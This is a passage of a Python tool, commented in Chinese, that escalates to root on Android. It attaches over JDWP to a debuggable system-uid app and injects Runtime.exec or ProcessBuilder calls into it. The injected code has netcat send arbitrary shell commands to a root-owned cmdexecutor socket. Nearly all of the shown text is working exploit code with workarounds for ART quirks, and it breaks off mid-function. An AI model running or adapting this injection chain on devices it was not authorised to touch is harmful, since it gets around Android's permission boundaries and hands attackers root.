#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
root_via_jdwp.py —— 绕过 /dev/socket/cmdexecutor 的 0660 root:system 限制

问题：socket 属主 root、属组 system(1000)、权限 0660。adb shell 是 uid 2000，
      无论 SELinux 是否 Permissive，DAC 这一关就过不去，connect() 直接 EACCES。

思路：找一个 uid=1000 且 debuggable 的进程（默认 me.phh.treble.app），
      用 JDWP 在它内部调 Runtime.exec，让它以 system 身份去连接 socket。
      uid 1000 正好是 socket 的属组，组权限 rw 生效。

链路：host ──adb──> JDWP(app, uid1000) ──Runtime.exec──> sh ce_send.sh
          └─> nc -U /dev/socket/cmdexecutor ──> cmdexecutor(root) ──> popen(cmd)

用法：
    python3 root_via_jdwp.py doctor
    python3 root_via_jdwp.py exec 'id'
    python3 root_via_jdwp.py exec 'ls -l /data/adb'
    python3 root_via_jdwp.py            # 默认跑 Shizuku starter
"""

from __future__ import annotations

import argparse
import os
import re
import shutil
import socket
import struct
import subprocess
import sys
import threading
import time

# ---------------------------------------------------------------- 常量

SOCK_PATH = "/dev/socket/cmdexecutor"
TMP = "/data/local/tmp"
F_FRAME = TMP + "/ce_frame.bin"
F_SCRIPT = TMP + "/ce_send.sh"
F_REPLY = TMP + "/ce_reply.bin"

DEFAULT_PKG = "me.phh.treble.app"
DEFAULT_CMD = ("shell /data/app/~~8k6HTeW6df260nvGCchbOw==/"
               "moe.shizuku.privileged.api-5BczI1N0kqd0dReHBrzF1Q==/"
               "lib/arm64/libshizuku.so")

MAX_PAYLOAD = 511          # readbuf: 1 <= size <= 0x1ff，含 "<pid>|" 前缀
HANDSHAKE = b"JDWP-Handshake"

# 断点挂起策略：1=只挂命中线程 2=挂起整个 VM。
# 1 对系统最温和；个别 ART 构建不接受「只挂一个线程就 invoke」，可切到 2。
BP_POLICY = 1

# 设备侧脚本：依次尝试各 netcat，成功的判据是回复文件非空
SEND_SH = """#!/system/bin/sh
# ce_send.sh <frame> <reply>   由 root_via_jdwp.py 生成
F="$1"; O="$2"
for NC in "/system/bin/toybox nc" "/system/bin/nc" "/system/xbin/nc" "busybox nc"; do
    : > "$O" 2>/dev/null
    $NC -U {sock} < "$F" > "$O" 2>/dev/null
    [ -s "$O" ] && exit 0
done
exit 1
"""


def _c(t, color=""):
    if not sys.stdout.isatty() or os.environ.get("NO_COLOR"):
        return t
    return "%s%s%s" % (color, t, "\033[0m")


DIM, YEL, RED, GRN, CYN = "\033[2m", "\033[33m", "\033[31m", "\033[32m", "\033[36m"


# ---------------------------------------------------------------- adb

class Adb:
    def __init__(self, serial=None, binary="adb"):
        self.serial = serial
        self.binary = binary or "adb"
        self.prefix = [self.binary] + (["-s", serial] if serial else [])

    def run(self, *args, timeout=60, binary_out=False):
        return subprocess.run(self.prefix + list(args), capture_output=True,
                              text=not binary_out, timeout=timeout)

    def shell(self, cmd, timeout=30):
        r = self.run("shell", cmd, timeout=timeout)
        return (r.stdout or "").strip()

    def push(self, local, remote):
        r = self.run("push", local, remote, timeout=60)
        if r.returncode != 0:
            raise RuntimeError("adb push 失败: %s" % (r.stderr or r.stdout).strip())

    def present(self):
        r = self.run("devices", timeout=15)
        for line in r.stdout.splitlines()[1:]:
            p = line.split()
            if len(p) >= 2 and p[1] == "device":
                return p[0]
        return None


def first_device(adb_bin="adb"):
    r = subprocess.run([adb_bin, "devices"], capture_output=True, text=True, timeout=15)
    for line in r.stdout.splitlines()[1:]:
        p = line.split()
        if len(p) >= 2 and p[1] == "device":
            return p[0]
    raise RuntimeError("没有可用的 adb 设备（检查 USB 调试授权）")


# ---------------------------------------------------------------- JDWP 客户端

# 只列本脚本会实际撞到的几个，其余按 UNKNOWN 处理
JDWP_ERRORS = {
    10: ("INVALID_THREAD", "线程 id 无效 / 已退出 / 状态不允许 invoke，换线程重试"),
    13: ("THREAD_NOT_SUSPENDED", "目标线程没挂起，InvokeMethod 要求线程先 suspend"),
    20: ("INVALID_OBJECT", "对象 id 失效（对象已被 GC 或进程重启）"),
    21: ("INVALID_CLASS", "类 id 失效"),
    22: ("CLASS_NOT_PREPARED", "类还没 prepare，需等类初始化完成"),
    23: ("INVALID_METHODID", "方法 id 不存在（签名不匹配）"),
    26: ("INVALID_FIELDID", "字段 id 不存在"),
    99: ("NOT_IMPLEMENTED", "该构建没实现这条命令（或 command set / command 编号写错）"),
    112: ("VM_DEAD", "VM 已退出（进程挂了）"),
    113: ("INTERNAL", "ART JDWP 内部错误"),
    502: ("ALREADY_INVOKING", "同一线程上有 invoke 未返回，不能再嵌套调用"),
}


THREAD_STATUS = {0: "ZOMBIE", 1: "RUNNING", 2: "SLEEPING", 3: "MONITOR", 4: "WAIT"}


class JdwpError(Exception):
    def __init__(self, code):
        self.code = code
        name, hint = JDWP_ERRORS.get(code, ("UNKNOWN", ""))
        self.name = name
        self.hint = hint
        msg = "JDWP 错误码 %d (%s)" % (code, name)
        if hint:
            msg += "：" + hint
        super().__init__(msg)


class _Reader:
    def __init__(self, data, obj_size):
        self.d = data
        self.i = 0
        self.obj = obj_size

    def u1(self):
        v = self.d[self.i]
        self.i += 1
        return v

    def u2(self):
        v = struct.unpack_from(">H", self.d, self.i)[0]
        self.i += 2
        return v

    def u4(self):
        v = struct.unpack_from(">I", self.d, self.i)[0]
        self.i += 4
        return v

    def raw(self, n):
        v = self.d[self.i:self.i + n]
        self.i += n
        return v

    def oid(self, size=None):
        return int.from_bytes(self.raw(size or self.obj), "big")

    def string(self):
        return self.raw(self.u4()).decode("utf-8", "replace")

    def remaining(self):
        return len(self.d) - self.i

    # tagged-object 的长度由 tag 自己决定：null(0) 一个字节都不跟，
    # void('V') 同理。写成固定 self.obj 会让 null 返回值多吞 8 字节，
    # 后面的 exception 字段整体错位，报出「tag=76 obj=0x0」这种鬼话。
    _FIXED = {0x5A: 1, 0x42: 1, 0x43: 2, 0x53: 2, 0x49: 4, 0x46: 4, 0x4A: 8, 0x44: 8}
    _OBJ = (0x4C, 0x5B, 0x74, 0x67, 0x6C, 0x63, 0x73)   # L [ t g l c s

    def tagged(self):
        if not self.remaining():
            return 0, b""
        tag = self.u1()
        if tag == 0 or tag == 0x56:                # null / void
            return tag, b""
        if tag in self._OBJ:
            return tag, self.raw(self.obj)
        n = self._FIXED.get(tag, 0)
        return tag, self.raw(n)


class Jdwp:
    def __init__(self, sock, handshake=True):
        self.s = sock
        self.rid = 0
        self.obj = self.mid = self.rtid = 8
        if handshake:
            self.s.sendall(HANDSHAKE)
            if self._read(len(HANDSHAKE)) != HANDSHAKE:
                raise RuntimeError("JDWP 握手失败")
        self.idsizes()

    def _read(self, n):
        buf = b""
        while len(buf) < n:
            c = self.s.recv(n - len(buf))
            if not c:
                raise ConnectionError("JDWP 连接被关闭")
            buf += c
        return buf

    def send(self, cs, cmd, data=b""):
        self.rid += 1
        self.s.sendall(struct.pack(">IIBB", 11 + len(data), self.rid, 0, cs)
                       + bytes([cmd]) + data)
        return self.rid

    def command(self, cs, cmd, data=b""):
        self.send(cs, cmd, data)
        while True:
            hdr = self._read(11)
            ln, _rid, flags = struct.unpack(">IIB", hdr[:9])
            body = self._read(ln - 11) if ln > 11 else b""
            if flags & 0x80:
                err = struct.unpack(">H", hdr[9:11])[0]
                if err:
                    raise JdwpError(err)
                return body

    def idsizes(self):
        r = _Reader(self.command(1, 7), 8)
        r.u4()                       # fieldIDSize
        self.mid = r.u4()
        self.obj = r.u4()
        self.rtid = r.u4()
        r.u4()

    def idb(self, v, size=None):
        if isinstance(v, (bytes, bytearray)):      # invoke 返回的是原始字节
            return bytes(v)
        return int(v).to_bytes(size or self.obj, "big")

    def class_by_sig(self, sig):
        b = sig.encode()
        r = _Reader(self.command(1, 2, struct.pack(">I", len(b)) + b), self.obj)
        n = r.u4()
        if not n:
            raise RuntimeError("类未加载: %s" % sig)
        r.u1()
        return r.oid(self.rtid)

    def find_method(self, rtid, name, sig):
        r = _Reader(self.command(2, 5, self.idb(rtid, self.rtid)), self.obj)
        for _ in range(r.u4()):
            mid = r.oid(self.mid)
            n = r.string()
            s = r.string()
            r.u4()
            if n == name and s == sig:
                return mid
        raise RuntimeError("找不到方法 %s%s" % (name, sig))

    def threads(self):
        r = _Reader(self.command(1, 4), self.obj)
        return [r.oid() for _ in range(r.u4())]

    def thread_name(self, tid):
        return _Reader(self.command(11, 1, self.idb(tid)), self.obj).string()

    def thread_status(self, tid):
        """返回 (threadStatus, suspendStatus)。

        threadStatus: 0=ZOMBIE 1=RUNNING 2=SLEEPING 3=MONITOR 4=WAIT
        suspendStatus: 0=未挂起 1=已挂起
        """
        r = _Reader(self.command(11, 4, self.idb(tid)), self.obj)
        return r.u4(), r.u4()

    def thread_suspend(self, tid):
        self.command(11, 2, self.idb(tid))

    def thread_resume(self, tid):
        self.command(11, 3, self.idb(tid))

    def create_string(self, s):
        b = s.encode("utf-8")
        body = struct.pack(">I", len(b)) + b
        return _Reader(self.command(1, 11, body), self.obj).oid()

    def suspend(self):
        self.command(1, 8)

    def resume(self):
        # 必须等回复：不等就关 socket 的话，resume 包可能还没被 runtime 处理，
        # 连接一断，ART 会发现「仍有线程处于 suspend」并直接 abort。
        self.command(1, 9)

    def dispose(self):
        """VM.Dispose：协议规定的「调试器正常退出」。

        直接 close() 是异常断开，libjdwp 在很多构建上会顺手把进程带走。
        """
        try:
            self.command(1, 6)
        except Exception:
            pass

    def string_value(self, sid):
        return _Reader(self.command(10, 1, self.idb(sid)), self.obj).string()

    def _exc_text(self, exc_val, thread):
        """把异常对象转成 "java.lang.XXX: msg"。

        ART 只回一个对象 id，光看 id 完全不知道发生了什么；抛的到底是
        ClassNotFoundException 还是 ExceptionInInitializerError，决定了
        下一步该换哪条路，所以这里顺手读一下 toString()。
        """
        eid = int.from_bytes(exc_val or b"", "big")
        if not eid:
            return ""
        try:
            th = self.class_by_sig("Ljava/lang/Throwable;")
            m_ts = self.find_method(th, "toString", "()Ljava/lang/String;")
            # diag=False：toString 自己再抛异常时不再回头读异常文本，
            # 否则 _exc_text → invoke → _exc_text 会无限递归。
            tag, sref = self.invoke(eid, False, thread, m_ts, diag=False, cls=th)
            # 返回的是 String 对象，tag 为 'L'(0x4C)，内容是 8 字节 objid
            if not sref:
                return ""
            return self.string_value(int.from_bytes(sref, "big"))
        except Exception:
            return ""

    def invoke(self, target, static, thread, mid, args=(), want_hex=False,
               diag=True, cls=None):
        """InvokeStatic(3,3) / InvokeMethod(9,6)。

        规范里两者的字段不一样，这点极其容易写错：

            InvokeStatic : classID  threadID  methodID  args  options
            InvokeMethod : objectID threadID  **classID**  methodID  args  options

        InvokeMethod 在 threadID 之后多一个 classID（方法所属的类）。
        漏掉它，ART 会把 methodID 当 classID、把参数个数当 methodID，
        然后报 INVALID_OBJECT(20) —— 而 target 本身其实是好的
        （DisableCollection 能成功就是证明）。
        """
        if static:
            data = self.idb(target, self.rtid) + self.idb(thread)
        else:
            if cls is None:
                raise RuntimeError(
                    "实例调用必须传 cls：InvokeMethod 请求体里 threadID 之后还有 classID")
            data = self.idb(target, self.obj) + self.idb(thread) + self.idb(cls, self.rtid)
        data += self.idb(mid, self.mid)
        data += struct.pack(">I", len(args))
        for tag, val in args:
            data += bytes([tag]) + val
        data += struct.pack(">I", 0)
        b = self.command(3, 3, data) if static else self.command(9, 6, data)
        r = _Reader(b, self.obj)
        ret = r.tagged()
        exc = r.tagged()
        exc_tag, exc_val = exc
        eid = int.from_bytes(exc_val or b"", "big")
        # 判定「有没有异常」不能只看 tag：本机 ART（Android 10）在**成功**时
        # 会把 exception 字段写成 'L' + 全零，而不是规范的 0x00。
        # 实测 reply = 4c 000000000000 0014 | 4c 000000000000 0000，
        # 前半段是有效的 Runtime 对象，后半段是空对象。
        # 真正的异常对象 id 不可能为 0，所以以 id 非零为准。
        if exc_tag and eid:
            detail = "目标方法抛异常（tag=%d, obj=0x%x）" % (exc_tag, eid)
            if diag:
                # 先走纯查询命令拿类名（可靠），再试 toString（能带出 message）
                try:
                    detail += "\n    异常类型: " + self.object_class_sig(eid)
                except Exception as e2:
                    detail += "\n    (取异常类型失败: %s)" % e2
                text = self._exc_text(exc_val, thread)
                if text:
                    detail += "\n    异常: " + text
            if want_hex:
                detail += "\n    reply(%d bytes) = %s" % (len(b), b.hex())
            raise RuntimeError(detail)
        return ret

    def new_instance(self, cls, thread, mid, args=(), want_hex=False):
        """ClassType.NewInstance(3,4)：调构造器并拿到新对象引用。

        InvokeMethod 调 <init> 拿不到引用（规范里返回值是 void），
        想造对象必须用这条命令。
        """
        data = self.idb(cls, self.rtid) + self.idb(thread) + self.idb(mid, self.mid)
        data += struct.pack(">I", len(args))
        for tag, val in args:
            data += bytes([tag]) + val
        data += struct.pack(">I", 0)
        b = self.command(3, 4, data)
        r = _Reader(b, self.obj)
        tag, val = r.tagged()
        exc_tag, exc_val = r.tagged()
        eid = int.from_bytes(exc_val or b"", "big")
        # 同 invoke：成功时 ART 也可能回 'L' + 全零，以 id 非零为准
        if exc_tag and eid:
            detail = "构造器抛异常（tag=%d, obj=0x%x）" % (exc_tag, eid)
            text = self._exc_text(exc_val, thread)
            if text:
                detail += "\n    异常: " + text
            if want_hex:
                detail += "\n    reply(%d bytes) = %s" % (len(b), b.hex())
            raise RuntimeError(detail)
        return int.from_bytes(val, "big")

    # ---- 辅助：构造 String[]、调用 exec ----
    def array_values(self, arr_id, n):
        """ArrayReference.GetValues(13,2)：读回数组元素，确认 SetValues 真的写进去了。"""
        body = self.idb(arr_id) + struct.pack(">I", 0) + struct.pack(">I", n)
        r = _Reader(self.command(13, 2, body), self.obj)
        r.u4()                       # 回复体开头是 int count，先跳过
        return [r.tagged() for _ in range(n)]

    def object_class_sig(self, oid):
        """不靠 toString，直接 ObjectReference.ReferenceType + Signature 拿类名。

        toString() 需要再进一次 invoke，失败概率不低；这两条是纯查询命令，
        只要对象 id 有效就一定能拿到类型名，用来判断到底抛了什么。
        """
        r = _Reader(self.command(9, 1, self.idb(oid)), self.obj)
        r.u1()
        rtid = r.oid(self.rtid)
        return _Reader(self.command(2, 1, self.idb(rtid, self.rtid)), self.obj).string()

    def new_string_array(self, items, verbose=False):
        """造一个 java.lang.String[]，返回数组对象 id。

        Runtime.exec(String) 走的是 StringTokenizer，**不经过 shell**，
        `id > /sdcard/x` 里的 `>` 会被当成普通参数传给 id，重定向根本不生效。
        要重定向只能用 exec(String[])，也就是必须把 {"sh","-c",cmd} 造出来。
        """
        at = self.class_by_sig("[Ljava/lang/String;")
        r = _Reader(self.command(4, 1, self.idb(at, self.rtid) +
                                 struct.pack(">I", len(items))), self.obj)
        arr = r.tagged()[1]
        arr_id = int.from_bytes(arr, "big")
        if not arr_id:
            raise RuntimeError("ArrayType.NewInstance 没返回数组对象")
        # NewInstance / CreateString 的对象在 ART registry 里只被弱引用，
        # 后面任何一次 GC 都会把数组或字符串收掉，SetValues/exec 就报 INVALID_OBJECT。
        # 必须逐个 DisableCollection 钉住，否则整条数组链在 GC 后失效。
        try:
            self.command(9, 7, self.idb(arr_id))   # 钉住数组
        except Exception:
            pass
        vals = b""
        for s in items:
            sid = self.create_string(s)
            try:
                self.command(9, 7, self.idb(sid))  # 钉住字符串
            except Exception:
                pass
            vals += bytes([0x73]) + self.idb(sid)
        body = self.idb(arr_id) + struct.pack(">I", 0) + struct.pack(">I", len(items)) + vals
        self.command(13, 3, body)
        if verbose:
            got = self.array_values(arr_id, len(items))
            shown = ["0x%x" % int.from_bytes(v, "big") if t else "null"
                     for t, v in got]
            print(_c("    数组写入校验: %s" % ", ".join(shown), DIM), file=sys.stderr)
        return arr_id

    # ART / JDWP 自己的线程，拿它们当 invoke 载体必报 INVALID_THREAD(10)
    _SKIP = ("JDWP", "Signal Catcher", "perfetto", "HeapTaskDaemon",
             "FinalizerWatchdogDaemon", "Jit thread pool", "Profile Saver")

    def threads_info(self):
        """列出 (tid, name, status)，丢掉已退出和 JDWP 自身的线程。

        AllThreads 会带回刚死掉、还没从链表里摘干净的线程（status=ZOMBIE），
        拿这种线程去 invoke 就是 INVALID_THREAD(10) 的主要来源。
        """
        out = []
        for tid in self.threads():
            try:
                name = self.thread_name(tid)
            except JdwpError:
                name = ""
            if any(k in name for k in self._SKIP):
                continue
            try:
                st, _ = self.thread_status(tid)
            except JdwpError as e:
                if e.code in (10, 20):
                    continue                      # 线程已不存在
                if e.code == 99:
                    st = -1                       # 该构建没实现 Status，别阻塞注入
                else:
                    raise
            if st == 0:                           # ZOMBIE
                continue
            out.append((tid, name, st))
        return out

    def thread_candidates(self, prefer=None):
        """按「能执行 Java 代码」的优先级排序：main → 其余 RUNNING → 其它。"""
        cands = self.threads_info()
        if prefer:
            return ([c for c in cands if c[1] == prefer] +
                    [c for c in cands if c[1] != prefer])
        return sorted(cands, key=lambda c: (c[1] != "main", c[2] != 1))

    # ---- 断点触发式注入（jdwp-shellifier 用同一套机制） ----
    def find_method_loose(self, rtid, name):
        """只按方法名找，返回 (methodID, 描述符)。用于不想硬编码签名时。"""
        r = _Reader(self.command(2, 5, self.idb(rtid, self.rtid)), self.obj)
        for _ in range(r.u4()):
            mid = r.oid(self.mid)
            n = r.string()
            s = r.string()
            r.u4()
            if n == name:
                return mid, s
        raise RuntimeError("类里没有方法 %s" % name)

    def set_breakpoint(self, rtid, mid, code_index=0, policy=None):
        if policy is None:
            policy = BP_POLICY
        """EventRequest.Set + LocationOnly。

        policy 是 suspendPolicy：0=NONE 1=EVENT_THREAD 2=ALL。
        用 1 而不是 jdwp-shellifier 习惯的 2 —— 2 会在每次命中时挂起整个 VM，
        而 Handler#dispatchMessage 这类热点方法每秒可能命中几十次，整个进程
        会被反复冻住（表现为 ANR / watchdog 杀进程）。invoke 只要求「目标线程
        处于挂起状态」，只挂命中线程就够了。
        """
        loc = bytes([1]) + self.idb(rtid, self.rtid) + self.idb(mid, self.mid)
        loc += struct.pack(">Q", code_index)
        body = bytes([2, policy]) + struct.pack(">I", 1) + bytes([7]) + loc
        return struct.unpack(">I", self.command(15, 1, body))[0]

    def clear_breakpoint(self, reqid):
        try:
            self.command(15, 2, bytes([2]) + struct.pack(">I", reqid))
        except Exception:
            pass

    def wait_packet(self, timeout=15.0):
        """等一个 VM 主动发来的事件包（flags=0），期间到来的回复会被丢弃。"""
        self.s.settimeout(timeout)
        try:
            hdr = self._read(11)
        except (socket.timeout, TimeoutError):
            return None
        ln, rid, flags = struct.unpack(">IIB", hdr[:9])
        body = self._read(ln - 11) if ln > 11 else b""
        if flags & 0x80:
            return ("reply", rid, body, hdr[9:11])
        return ("event", hdr[9], hdr[10], body)


class JdwpUnavailable(RuntimeError):
    """JDWP 端口存在但握不上手：进程不可调试，或被别的调试器占用。"""

    def __init__(self, why):
        self.why = why
        super().__init__(why)


class ThreadInvokeUnsupported(RuntimeError):
    """单线程挂起成功，但 InvokeMethod 仍一律 INVALID_THREAD。

    说明该 ART 构建不接受「挂一个线程、在它上面 invoke」这种组合，
    只能退回 VM.Suspend（SuspendAll）后再 invoke。
    """


def handshake_probe(host, port, retries=3, delay=0.4):
    """返回 (socket, None) 或 (None, 原因)。

    TCP 连得上却立刻 EOF，是 adbd 的 jdwp 转发在「socket 在、运行时没给通道」时的
    表现 —— 要么该 pid 不可调试，要么已经被别的调试器占住（ART 只接受一个）。
    """
    last = "refused"
    for _ in range(retries):
        try:
            s = socket.create_connection((host, port), timeout=3)
        except OSError as e:
            last = "refused:%s" % e
            time.sleep(delay)
            continue
        got = b""
        try:
            s.settimeout(4)
            s.sendall(HANDSHAKE)
            while len(got) < len(HANDSHAKE):
                chunk = s.recv(len(HANDSHAKE) - len(got))
                if not chunk:
                    break
                got += chunk
        except OSError:
            pass
        if got == HANDSHAKE:
            return s, None
        s.close()
        last = "closed" if not got else "bad-handshake"
        time.sleep(delay)
    return None, last


def _exec_on_some_thread(j, rt, m_get, m_exec, sid, prefer=None, verbose=False):
    """逐个线程试 invoke：ART 对不同线程的受理情况差别很大，必须能换。

    InvokeMethod 的 thread 字段只能填「已经挂起、且仍然存活」的线程；
    填错就得 INVALID_THREAD(10)。而 AllThreads 里混着刚死的线程和
    JDWP 自身的 native 线程，所以这里先筛后试，失败就换下一个。
    """
    cands = j.thread_candidates(prefer)
    if not cands:
        raise RuntimeError("拿不到可用线程（VM.AllThreads 为空，进程可能正在退出）")

    last = None
    any_suspend_ok = False
    for tid, name, st in cands:
        label = "%s(0x%x, st=%d)" % (name or "?", tid, st)
        try:
            j.thread_suspend(tid)
            # 挂起是异步的：ART 对停在 native 里的线程会先受理、后生效。
            # 不等它真的生效就 invoke，拿到的就是 INVALID_THREAD。
            ss = -1
            for _ in range(4):
                try:
                    _, ss = j.thread_status(tid)
                except JdwpError:
                    break
                if ss == 1:
                    break
                time.sleep(0.05)
            any_suspend_ok = any_suspend_ok or (ss == 1)
            if verbose and ss != 1:
                print(_c("    · %s suspend 受理但未生效（suspendStatus=%s）" % (label, ss),
                         DIM), file=sys.stderr)
        except JdwpError as e:
            last = e
            if verbose:
                print(_c("    · 跳过 %s：suspend 失败 %s" % (label, e.name), DIM),
                      file=sys.stderr)
            continue
        try:
            _, runtime = j.invoke(rt, True, tid, m_get)
            j.invoke(runtime, False, tid, m_exec, [(0x73, j.idb(sid))], cls=rt)
            if verbose:
                print(_c("    · invoke 成功于 %s" % label, DIM), file=sys.stderr)
            return tid, name
        except JdwpError as e:
            last = e
            # 10/13：线程不肯干活；20：对象失效；502：该线程上有未返回的 invoke
            if e.code not in (10, 13, 20, 502):
                raise
            if verbose:
                print(_c("    · 跳过 %s：%s" % (label, e.name), DIM), file=sys.stderr)
        finally:
            try:
                j.thread_resume(tid)          # 等回复，确保真的恢复
            except Exception:
                pass

    if last is not None and getattr(last, "code", None) == 99:
        raise last            # 单线程挂起这条路本身不被支持，交给上层退回 VM.Suspend
    if any_suspend_ok:
        raise ThreadInvokeUnsupported(
            "%d 个线程都挂起成功了，invoke 仍被拒（%s）" % (len(cands), last))
    raise RuntimeError(
        "%d 个线程全部拒绝 invoke（最后一个错误：%s）\n"
        "  可试：--thread <线程名> 指定载体，或 --vm-suspend 退回全局挂起"
        % (len(cands), last))


def _exec_vm_suspend(j, rt, m_get, m_exec, sid, prefer=None):
    """退回 VM.Suspend：整体挂起，任意线程都能当载体，是所有构建都支持的兜底。"""
    cands = j.thread_candidates(prefer)
    if not cands:
        raise RuntimeError("拿不到可用线程（VM.AllThreads 为空）")
    j.suspend()
    try:
        tid = cands[0][0]
        _, runtime = j.invoke(rt, True, tid, m_get)
        j.invoke(runtime, False, tid, m_exec, [(0x73, j.idb(sid))], cls=rt)
    finally:
        try:
            j.resume()                 # 等回复，别让 VM 带着挂起状态被断开
        except Exception:
            pass


def _parse_composite(body):
    """Composite 事件：policy(u1) + count(u4) + 若干事件。只取第一个。"""
    r = _Reader(body, 8)
    policy = r.u1()
    n = r.u4()
    if not n:
        return policy, None
    kind = r.u1()
    reqid = r.u4()
    tid = r.oid()
    return policy, (kind, reqid, tid)


class BreakpointHitFailed(RuntimeError):
    """断点命中了，但命中之后的 invoke 失败。

    这种情况换断点没有意义（命中点本身是对的），而且换候选会二次连接一个
    可能已经被搞挂的 VM，所以外层直接抛出、不再降级。
    """


def _pick_invoke_thread(j, ev_tid):
    """事件里的线程 id 优先；对不上 AllThreads 时退回到被挂起的那个线程。

    实测某机：handleReceiver 命中时事件报 thread=0x2，而 AllThreads 里 main 是 0x3。
    事件线程 id 在部分 ART 构建上不能直接拿去 invoke（会 INVALID_THREAD），
    但被挂起的那个线程一定在 AllThreads 里、且 suspendStatus=1，用它更稳。
    """
    try:
        ids = j.threads()
    except Exception:
        return ev_tid
    if ev_tid in ids:
        return ev_tid
    sus = []
    for t in ids:
        try:
            _st, ss = j.thread_status(t)
        except JdwpError:
            continue
        if ss == 1:
            sus.append(t)
    if not sus:
        return ev_tid
    for t in sus:
        try:
            if j.thread_name(t) == "main":
                return t
        except JdwpError:
            pass
    return sus[0]


def _keep_alive(j, oid, verbose):
    """ObjectReference.DisableCollection(9,7)。

    invoke 返回的对象在 ART 的 registry 里只被弱引用挂着，中间任何一条
    命令（尤其是触发类加载的）都可能顺带一次 GC 把它收掉，下一步用就
    报 INVALID_OBJECT(20)。先钉住它。
    """
    try:
        j.command(9, 7, j.idb(oid))
        if verbose:
            print(_c("    DisableCollection(0x%x) 成功" % oid, DIM), file=sys.stderr)
        return True
    except Exception as e:
        if verbose:
            print(_c("    DisableCollection(0x%x) 失败：%s" % (oid, e), YEL),
                  file=sys.stderr)
        return False


def _squeeze_cmd(cmd):
    """把命令压成「只有 sh -c 两个分隔空格」的形式，供 exec(String) 用。

    `Runtime.exec(String)` 用 StringTokenizer 按空白分词，不经过 shell：

        id > /sdcard/x 2>&1   →  ["id", ">", "/sdcard/x", "2>&1"]   ← 全错

    压成 `id>/sdcard/x` 之后才是 {"sh", "-c", "id>/sdcard/x"} 三个词。
    `2>&1` 这种 fd 复制必须整段丢掉——留着就必然带一个空格，而把空格去掉
    会变成 `cmd.txt2>&1`，shell 会把它当成文件名的一部分。
    压缩后仍有空格就返回 None，交给数组版。
    """
    c = re.sub(r"\s*\d*>&\d+", "", cmd)              # 2>&1 / 1>&2
    c = re.sub(r"\s*\d*>\s*/dev/null", "", c)        # 2>/dev/null
    c = re.sub(r"\s*([<>|&;])\s*", r"\1", c).strip()
    if " " in c or "\t" in c:
        return None
    return c


def _exec_via_runtime_string(j, tid, cmd, verbose):
    """完全不用 String[] 的最短路径：exec(String)。

    Runtime.exec(String) 用 StringTokenizer 按空白切 argv，不经过 shell；
    本工具的 cmd 固定是 "sh <脚本> <frame> <reply>" 这种纯 argv，没有
    重定向/管道等 shell 元字符，切出来正好是对的，直接整串传即可。
    """
    rtc = j.class_by_sig("Ljava/lang/Runtime;")
    m_get = j.find_method(rtc, "getRuntime", "()Ljava/lang/Runtime;")
    m_exec = j.find_method(rtc, "exec", "(Ljava/lang/String;)Ljava/lang/Process;")
    sid = j.create_string(cmd)
    _tag, val = j.invoke(rtc, True, tid, m_get, want_hex=verbose)
    runtime = int.from_bytes(val, "big")
    if not runtime:
        raise RuntimeError("Runtime.getRuntime() 返回了空对象")
    if verbose:
        print(_c("    Runtime.getRuntime() -> 0x%x" % runtime, DIM), file=sys.stderr)
    _keep_alive(j, runtime, verbose)
    j.invoke(runtime, False, tid, m_exec, [(0x73, j.idb(sid))],
             want_hex=verbose, cls=rtc)
    if verbose:
        print(_c("    exec(String) 已调用：%s" % cmd, DIM), file=sys.stderr)


def _exec_via_runtime_array(j, tid, cmd, verbose):
    rtc = j.class_by_sig("Ljava/lang/Runtime;")
    m_get = j.find_method(rtc, "getRuntime", "()Ljava/lang/Runtime;")
    m_exec = j.find_method(rtc, "exec", "([Ljava/lang/String;)Ljava/lang/Process;")
    # 关键顺序：参数必须在 getRuntime **之前**造好。
    # class_by_sig("[Ljava/lang/String;") 若触发数组类加载，可能顺带一次 GC；
    # 把这条命令夹在 getRuntime 和 exec 之间，刚拿到的 Runtime 就被回收了。
    arr = j.new_string_array(["/system/bin/sh", "-c", cmd], verbose=verbose)
    _tag, val = j.invoke(rtc, True, tid, m_get, want_hex=verbose)
    runtime = int.from_bytes(val, "big")
    if not runtime:
        raise RuntimeError("Runtime.getRuntime() 返回了空对象")
    if verbose:
        print(_c("    Runtime.getRuntime() -> 0x%x" % runtime, DIM), file=sys.stderr)
    _keep_alive(j, runtime, verbose)
    # 下一条命令就是 exec，中间不再插任何东西
    j.invoke(runtime, False, tid, m_exec, [(0x5B, j.idb(arr))], want_hex=verbose,
             cls=rtc)
    if verbose:
        print(_c("    exec(String[]) 已调用", DIM), file=sys.stderr)


def _exec_via_processbuilder(j, tid, cmd, verbose):
    """Runtime.getRuntime() 是 synchronized 静态方法，部分 ART 构建在
    「只挂起单线程」的状态下会拒绝执行并抛异常。ProcessBuilder 的构造器和
    start() 都不带 synchronized，是更温和的一条路。"""
    pb = j.class_by_sig("Ljava/lang/ProcessBuilder;")
    m_init = j.find_method(pb, "<init>", "([Ljava/lang/String;)V")
    m_start = j.find_method(pb, "start", "()Ljava/lang/Process;")
    arr = j.new_string_array(["/system/bin/sh", "-c", cmd], verbose=verbose)
    obj = j.new_instance(pb, tid, m_init, [(0x5B, j.idb(arr))], want_hex=verbose)
    if not obj:
        raise RuntimeError("ProcessBuilder 构造返回空对象")
    if verbose:
        print(_c("    new ProcessBuilder -> 0x%x" % obj, DIM), file=sys.stderr)
    _keep_alive(j, obj, verbose)
    j.invoke(obj, False, tid, m_start, want_hex=verbose, cls=pb)
    if verbose:
        print(_c("    ProcessBuilder.start() 已调用", DIM), file=sys.stderr)


def _exec_on_debug_thread(j, tid, cmd, verbose):
    """在断点线程上执行一条 shell 命令，几条路依次降级。"""
    errors = []
    for name, fn in (("Runtime.exec(String)", _exec_via_runtime_string),
                     ("Runtime.exec(String[])", _exec_via_runtime_array),
                     ("ProcessBuilder.start()", _exec_via_processbuilder)):
        try:
            fn(j, tid, cmd, verbose)
            return
        except Exception as e:
            errors.append("%s → %s" % (name, e))
            if verbose:
                print(_c("    %s 不行：%s" % (name, e), YEL), file=sys.stderr)
    raise RuntimeError("三条执行路径都失败：\n  " + "\n  ".join(errors))


def _breakpoint_once(host, port, cmd_string, break_on, trigger, timeout, verbose):
    cls, _, meth = break_on.partition("#")
    if not meth:
        raise RuntimeError("--break-on 需要写成 包名.类名#方法名")
    sig = "L" + cls.replace(".", "/") + ";"

    s, why = handshake_probe(host, port)
    if s is None:
        raise JdwpUnavailable(why)
    s.settimeout(timeout + 5)
    reqid = None
    ev_tid = None
    j = None
    proc = None
    try:
        j = Jdwp(s, handshake=False)
        rt = j.class_by_sig(sig)
        mid, msig = j.find_method_loose(rt, meth)
